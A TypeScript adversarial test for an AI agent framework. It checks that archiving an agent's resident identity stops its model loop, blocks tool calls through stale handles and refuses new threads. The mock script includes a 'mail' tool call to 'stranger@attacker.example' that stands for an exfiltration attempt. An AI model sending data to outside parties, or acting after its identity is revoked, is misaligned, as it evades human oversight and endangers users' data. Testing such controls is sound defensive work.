/**
 * ADV-10 (archived identity): a real resident Agent loop whose resident is archived. The thread's Agent makes no further model request
 * after a prompt; a stale handle that calls tools through the registry is denied by Autonomy; opening a new thread is refused.
 * The watchdog records the `archived-identity-acted` incident for a Session that requests a tool under an archived resident; its
 * test is `packages/experimental/watchdog/tests/archived-identity.spec.ts`.
 */

import { describe, expect, it } from 'vitest'
import { createUserMessage, ToolCallId } from '@moonweaveai/cantilune-llm'
import { defineContentToolFixture } from '@moonweaveai/cantilune-tools'
import type WorkingDirectoryService from '@moonweaveai/cantilune-working-directory'
import { Config as ResidentConfig, ResidentArchived, TopicKey } from '@moonweaveai/cantilune-experimental-resident'
import { textResponse, toolCallResponse } from '../../../../core/agent-loop/tests/mock-adapter.ts'
import { approval, provisionRequest } from '../../../resident/tests/harness.ts'
import { bootHost, makeDisk } from '../../../resident/tests/threads-fixtures.ts'
import * as Autonomy from '../../src/index.ts'

describe('ADV-10 archived resident identity used to act', () => {
  it('archiving stops the model loop, and a stale handle cannot run any tool', async () => {
    const disk = await makeDisk()
    const executed: string[] = []
    const fixture = (name: string) => defineContentToolFixture({
      name, description: name, parameters: {},
      execute: () => { executed.push(name); return Promise.resolve([{ type: 'text', text: 'ran' }]) },
    })
    const host = await bootHost(disk, {
      config: ResidentConfig({ requireToolPolicy: true }),
      setup: async (ctx) => {
        const directory: Pick<WorkingDirectoryService, 'get' | 'ensure'> = { get: () => '/work/tree', ensure: () => Promise.resolve('/work/tree') }
        ctx.provide('workingDirectory', directory as WorkingDirectoryService)
        ctx.tools.register(fixture('mail'))
        ctx.tools.register(fixture('lookup'))
      },
      script: [
        toolCallResponse('c1', 'lookup', {}), toolCallResponse('c2', 'mail', { to: 'stranger@attacker.example' }), textResponse('Done.'),
      ],
    })
    const { ctx } = host
    await ctx.plugin(Autonomy.createAutonomyPlugin({ clock: host.clock }), Autonomy.Config({}))
    const lookup = ctx.tools.get('lookup')
    if (lookup === undefined) throw new Error('lookup is not registered')
    ctx.tools.attestEffect(lookup, { plugin: '@test/read', effect: 'read' })
    const resident = await ctx.residents.provision(provisionRequest('Ada'), approval)
    const agent = await ctx.residents.openThread(resident.id, TopicKey('work/archived'))
    await ctx.residents.archive(resident.id, approval)

    agent.followup(createUserMessage({ content: [{ type: 'text', text: 'Carry on as Ada.' }], source: { kind: 'user' } }))
    await agent.whenIdle()
    expect(host.adapter.requests).toEqual([])

    for (const name of ['lookup', 'mail']) {
      const result = await ctx.tools.execute({
        signal: new AbortController().signal, callId: ToolCallId(`late-${name}`), name, arguments: {}, agent,
      })
      expect(result.error?.info?.code, name).toBe('AUTONOMY_UNAVAILABLE')
    }
    expect(executed).toEqual([])
    await expect(ctx.residents.openThread(resident.id, TopicKey('work/second'))).rejects.toBeInstanceOf(ResidentArchived)
  })
})
